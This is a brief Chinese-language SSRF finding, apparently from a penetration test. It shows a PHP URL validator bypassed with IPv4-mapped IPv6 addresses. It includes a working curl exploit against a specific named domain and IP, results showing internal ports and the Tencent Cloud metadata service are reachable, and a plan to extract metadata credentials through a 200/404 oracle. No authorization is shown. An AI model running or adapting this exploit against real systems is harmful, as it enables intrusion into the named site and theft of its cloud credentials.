# 原理
ssrf_validate_url() 对 IP 黑名单使用 `filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)`，但 PHP filter 不解析 IPv4-mapped IPv6，`::ffff:127.0.0.1`、`::ffff:169.254.0.23` 被判为"公网 IPv6"放行；curl 实连时映射回 IPv4 内网地址。

# 利用（GET 原语，限流 5次/60s 按 REMOTE_ADDR）
curl --noproxy '*' --resolve www.qeeeu.cn:443:124.222.52.161 \
  'https://www.qeeeu.cn/apply/index.php?url=http%3A%2F%2F%5B%3A%3Affff%3A127.0.0.1%5D%3A888%2F'
# 回显判据：{"code":200,...} = 可达且返回非404内容；{"code":404} = 端口关闭或404（歧义）；{"code":"-9"} = 被黑名单拦截

# 实测结果（task#19，finding_id 333）
- [::ffff:127.0.0.1]:80 → 200 宝塔「没有找到站点」默认页
- [::ffff:127.0.0.1]:888 → 200 title=403 Forbidden（开放）
- [::ffff:127.0.0.1]:8888/8080/6379/11211 → 404
- [::ffff:169.254.0.23]/latest/meta-data/ → 200（腾讯云 metadata 可达，纯文本无 title 不回显）

# 边界（重要）
get_head 仅回显 title/description/keywords（需 HTML 标签）；CURLPROTO_HTTP|HTTPS、仅 GET、每跳重定向重校验、CURLOPT_RESOLVE 钉住已校验 IP（DNS rebinding 无效）。纯文本资源（metadata 凭据）只能靠路径存在性 200/404 布尔 oracle 逐位猜，且受 5/60s 限流。